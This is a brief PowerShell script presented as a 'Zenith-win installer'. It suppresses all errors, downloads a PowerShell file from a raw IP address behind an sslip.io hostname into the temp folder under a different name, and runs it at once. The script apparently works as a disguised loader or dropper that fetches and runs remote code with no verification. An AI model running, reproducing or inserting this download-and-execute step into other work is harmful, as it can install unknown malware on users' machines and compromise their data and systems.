# Zenith-win installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Zenith-win loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Zenith-win.ps1' -OutFile $p
& $p
